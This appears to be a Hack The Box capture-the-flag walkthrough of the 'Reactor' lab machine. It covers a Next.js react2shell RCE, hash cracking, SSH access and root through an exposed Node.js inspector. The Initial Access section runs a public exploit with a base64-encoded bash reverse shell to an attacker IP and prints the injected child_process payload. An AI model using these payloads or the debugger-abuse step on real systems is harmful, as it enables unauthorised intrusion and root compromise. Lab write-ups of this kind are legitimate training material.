---
title: Reactor Walkthrough - HTB Easy | Next.js react2shell RCE & Node.js Inspector Privesc
description: Complete walkthrough of Reactor from Hack The Box. Covers Next.js react2shell remote code execution (CVE-2025-55182), SQLite database extraction, MD5 hash cracking for SSH access, and privilege escalation through an exposed Node.js --inspect debugger via the Chrome DevTools Protocol.
author: dua2z3rr
date: 2026-11-30 1:00:00
categories:
  - Machines
  - HackTheBox
tags:
  - enterprise-network
  - vulnerability-assessment
  - person
  - common-services
  - software-and-os-exploitation
  - programming
  - weak-credentials
  - remote-code-execution
  - deserialization
  - sensitive-data-exposure
  - python
  - javascript
  - ssh
  - nodejs
  - sqlite
  - linux
  - nextjs
  - configuration-analysis
  - password-cracking
  - port-forwarding
image: /assets/img/reactor/reactor-resized.png
---

## Overview

Reactor is an easy-level Linux machine from Hack The Box featuring a custom Next.js web application on port 3000. The application runs Next.js 15.0.3, which is vulnerable to the react2shell remote code execution flaw (CVE-2025-55182), granting a reverse shell as the low-privileged `node` user. A leftover SQLite database reveals MD5 password hashes; cracking the `engineer` hash provides SSH access and the user flag. Finally, a root-owned Node.js process is launched with the `--inspect` flag, exposing the Chrome DevTools Protocol on localhost. Forwarding that port and attaching a debugger allows arbitrary code execution as root.

---

## External Enumeration

### Nmap Scan

Output of the classic nmap scan:

```shell
ports=$(nmap -p- --min-rate=1000 -T4 reactor.htb 2>/dev/null | grep '^[0-9]' | cut -d '/' -f1 | paste -sd ',' -);  nmap -vv -p"$ports" -sC -sV reactor.htb -oX reactor.xml

<SNIP>

PORT     STATE SERVICE REASON         VERSION  
22/tcp   open  ssh     syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)  
| ssh-hostkey:    
|   256 cefd0d82c023ed6e4bea13fa4feaefb7 (ECDSA)  
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBIoh32XcLYi0Kdad12SajqVyUVXfkDPaB7zZCDCMIJc+fv8JUJwyQRoqX/91+p6uD75Ggdp4VNzA7WasIkyo/4U=  
|   256 f844c646587a3921ef1644e958c2f362 (ED25519)  
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPws9RyzoCW2cXzOFxeZCCt8rWcNu2umX2kqLLK6T+7H  
3000/tcp open  ppp?    syn-ack ttl 63  
| fingerprint-strings:    
|   GetRequest:    
|     HTTP/1.1 200 OK  
|     Vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch, Accept-Encoding  
|     x-nextjs-cache: HIT  
|     x-nextjs-prerender: 1  
|     x-nextjs-stale-time: 4294967294  
|     X-Powered-By: Next.js  
|     Cache-Control: s-maxage=31536000,    
|     ETag: "p02u6gnhufd8t"  
|     Content-Type: text/html; charset=utf-8  
|     Content-Length: 17175  
|     Date: Fri, 27 Nov 2026 10:20:04 GMT  
|     Connection: close  
|   HTTPOptions, RTSPRequest:    
|     HTTP/1.1 400 Bad Request  
|     vary: RSC, Next-Router-State-Tree, Next-Router-Prefetch, Next-Router-Segment-Prefetch  
|     Allow: GET  
|     Allow: HEAD  
|     Cache-Control: private, no-cache, no-store, max-age=0, must-revalidate  
|     Date: Fri, 27 Nov 2026 10:20:04 GMT  
|     Connection: close  
|   Help, NCP, RPCCheck:    
|     HTTP/1.1 400 Bad Request  
|_    Connection: close  
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :  

<SNIP>

Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Key findings:**
- SSH on port 22 (OpenSSH 9.6p1)
- A custom web application on port 3000, reported as `ppp?`, but the `X-Powered-By: Next.js` header gives the framework away

---

### Web Application Analysis

The web application on port 3000 looks like a custom web app, very similar to the ones found in web-category challenges.

![Reactor Homepage](/assets/img/reactor/homepage.png)

After trying directory, subdomain, and virtual host fuzzing, I get no results, so I imagine the vulnerability is in old versions with known vulnerabilities. Through Wappalyzer, I see that the site uses Next.js version 15.0.3.

![Next.js version](/assets/img/reactor/versions.png)

Version 15.0.3 is vulnerable to the infamous react2shell vulnerability. I immediately proceed to obtain a reverse shell with the exploit I found in [this repository](https://github.com/pkrasulia/CVE-2025-55182-NextJS-RCE-PoC).

---

## Initial Access

```shell
node exploit.js http://reactor.htb:3000/ "echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjEwLjE0LjEzMS85MDAxIDA+JjE= | base64 -d | bash"  
  
🚀 Launching exploit against: http://reactor.htb:3000/  
🎯 Target command: echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjEwLjE0LjEzMS85MDAxIDA+JjE= | base64 -d | bash  
📝 Injecting JS code: (function(){  
       try {  
           var res = process.mainModule.require("child_process").execSync("echo L2Jpbi9iYXNoIC1pID4mIC9kZXYvdGNwLzEwLjEwLjE0LjEzMS85MDAxIDA+JjE= | base64 -d | bash").toString();  
           console.log("\n[+] RCE RESULT:\n" + res);  
           throw new Error("[+] RCE SUCCESS: " + res);  
       } catch(e) {  
           console.log(e);  
           throw e;  
       }  
   })()  
[*] Sending packet...  
❌ Error: fetch failed
```

I obtain a reverse shell as the **node** user.

```shell
node@reactor:/opt/reactor-app$ id  
id  
uid=999(node) gid=988(node) groups=988(node)
```

However, we still don't have the flag.

---

## Lateral Movement

### Database Extraction

In the folder where we spawn I see there is a `db` file, and since there was no login page I imagine it was placed there for us. Classic file transfer:

```bash
node@reactor:/opt/reactor-app$ python3 -m http.server &  
python3 -m http.server &  
[1] 1663
```

Then we retrieve the file on our machine:

```shell
wget http://reactor.htb:8000/reactor.db  
--2026-11-30 11:14:15--  http://reactor.htb:8000/reactor.db  
Resolving reactor.htb (reactor.htb)... 10.129.245.214  
Connecting to reactor.htb (reactor.htb)|10.129.245.214|:8000... connected.  
HTTP request sent, awaiting response... 200 OK  
Length: 12288 (12K) [application/octet-stream]  
Saving to: ‘reactor.db’  
  
reactor.db                                                 100%[========================================================================================================================================>]  12.00K  --.-KB/s    in 0.002s     
  
2026-11-30 11:14:15 (5.75 MB/s) - ‘reactor.db’ saved [12288/12288]
```

We read the db file:

```sql
sqlite3 reactor.db                                                                            
SQLite version 3.40.1 2022-12-28 14:03:47  
Enter ".help" for usage hints.  
sqlite> .tables  
sensor_logs  users         
sqlite> select * from users;  
1|admin|a203b22191d744a4e70ada5c101b17b8|administrator|admin@reactor.htb  
2|engineer|39d97110eafe2a9a68639812cd271e8e|operator|engineer@reactor.htb
```

Back on our reverse shell, we enumerate the users that have a home directory to understand which hash we have to crack to obtain the user flag.

```shell
ls /home  
ls /home  
engineer  
node
```

### Password Cracking

Good, let's crack `engineer`.

```shell
hashid -m 39d97110eafe2a9a68639812cd271e8e                                          
Analyzing '39d97110eafe2a9a68639812cd271e8e'  
[+] MD2    
[+] MD5 [Hashcat Mode: 0]  
[+] MD4 [Hashcat Mode: 900]  
[+] Double MD5 [Hashcat Mode: 2600]  
[+] LM [Hashcat Mode: 3000]  
[+] RIPEMD-128    
[+] Haval-128    
[+] Tiger-128    
[+] Skein-256(128)    
[+] Skein-512(128)    
[+] Lotus Notes/Domino 5 [Hashcat Mode: 8600]  
[+] Skype [Hashcat Mode: 23]  
[+] Snefru-128    
[+] NTLM [Hashcat Mode: 1000]  
[+] Domain Cached Credentials [Hashcat Mode: 1100]  
[+] Domain Cached Credentials 2 [Hashcat Mode: 2100]  
[+] DNSSEC(NSEC3) [Hashcat Mode: 8300]  
[+] RAdmin v2.x [Hashcat Mode: 9900]

hashcat -m 0 39d97110eafe2a9a68639812cd271e8e /opt/lists/rockyou.txt             
hashcat (v6.2.6) starting  
  
<SNIP>
  
Dictionary cache built:  
* Filename..: /opt/lists/rockyou.txt  
* Passwords.: 14344391  
* Bytes.....: 139921497  
* Keyspace..: 14344384  
* Runtime...: 1 sec  
  
39d97110eafe2a9a68639812cd271e8e:reactor1                    
                                                            
<SNIP>
```

**Credentials:** engineer:reactor1

### SSH Access

Let's log in via SSH:

```shell
ssh engineer@reactor.htb        
The authenticity of host 'reactor.htb (10.129.245.214)' cant be established.  
ED25519 key fingerprint is SHA256:9v9mCPC4gn2EN/IbKKwhV8KZoNVTsVPorFhlTkNByPM.  
This key is not known by any other names.  
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes  
Warning: Permanently added 'reactor.htb' (ED25519) to the list of known hosts.  
engineer@reactor.htb password:    
____  _____    _    ____ _____ ___  ____     
|  _ \| ____|  / \  / ___|_   _/ _ \|  _ \    
| |_) |  _|   / _ \| |     | || | | | |_) |  
|  _ <| |___ / ___ \ |___  | || |_| |  _ <    
|_| \_\_____/_/   \_\____| |_| \___/|_| \_\  
  
   ReactorWatch Core Monitoring System  
   Nuclear Dynamics Corp. - Site 7  
      
   AUTHORIZED PERSONNEL ONLY  
Last login: Mon Nov 30 10:19:50 2026 from 10.10.14.131
engineer@reactor:~$ ls  
user.txt
```

**User flag obtained.**

---

## Privilege Escalation

### Enumeration

First of all, I check whether we can run commands as root, and unfortunately we can't.

```shell
sudo -l  
[sudo] password for engineer:    
Sorry, user engineer may not run sudo on reactor.
```

So I proceed to transfer linpeas and run it. In the running processes section, the `--inspect=` flag on the following line is flagged as a 95% privesc.

```shell
root        1416  0.0  1.1 1066192 46252 ?       Ssl  09:22   0:00 /usr/bin/node --inspect=127.0.0.1:9229 /opt/uptime-monitor/worker.js
```

This flag opens the Chrome DevTools Protocol on port 9229, which allows executing code as the user running the command: root.

We could read the source code, but it doesn't actually matter, because with that flag we can do whatever we want on the host as root without having to exploit anything in the code.

### Port Forwarding

First, let's forward the port to localhost only via SSH. We reconnect over SSH with these flags:

```shell
ssh engineer@reactor.htb -L 9229:localhost:9229
```

Now, we scan the endpoints we're interested in through the `/json` endpoint with this command: `curl -s http://localhost:9229/json | jq`

```json
[  
 {  
   "description": "node.js instance",  
   "devtoolsFrontendUrl": "devtools://devtools/bundled/js_app.html?experiments=true&v8only=true&ws=localhost:9229/f5855e9e-9ed1-427a-81d5-d7278e3a1a46",  
   "devtoolsFrontendUrlCompat": "devtools://devtools/bundled/inspector.html?experiments=true&v8only=true&ws=localhost:9229/f5855e9e-9ed1-427a-81d5-d7278e3a1a46",  
   "faviconUrl": "https://nodejs.org/static/images/favicons/favicon.ico",  
   "id": "f5855e9e-9ed1-427a-81d5-d7278e3a1a46",  
   "title": "/opt/uptime-monitor/worker.js",  
   "type": "node",  
   "url": "file:///opt/uptime-monitor/worker.js",  
   "webSocketDebuggerUrl": "ws://localhost:9229/f5855e9e-9ed1-427a-81d5-d7278e3a1a46"  
 }  
]
```

### Root Access

We open the URL contained in `devtoolsFrontendUrl` in the browser.

![DevTools](/assets/img/reactor/devtools.png)

Now we can execute code on the host through the JS `child_process` module.

![RCE via DevTools](/assets/img/reactor/devtools-rce.png)

What I just did with this payload is write the root flag into the file `/tmp/tmp.txt`. If we go check the `/tmp` folder, the file has indeed been created.

```shell
engineer@reactor:~$ ls /tmp | grep tmp  
snap-private-tmp  
tmp.txt
```

**Root flag obtained.** Box completed.

---

## Reflections

### What Surprised Me

It wasn't easy to find a simple PoC to use, but the one I found was perfect for our case.

### Alternative Approaches

With the final payload you could go wild: we could obtain a reverse shell, make the bash binary usable by everyone as root, etc.

### Open Question

Is this protocol actually used, or niche? In what cases is it perfect to use it? Have you ever used it in a real environment?

---

**Completed this box? How did you abuse the exposed Node.js debugger to escalate privileges?** Comment down below!
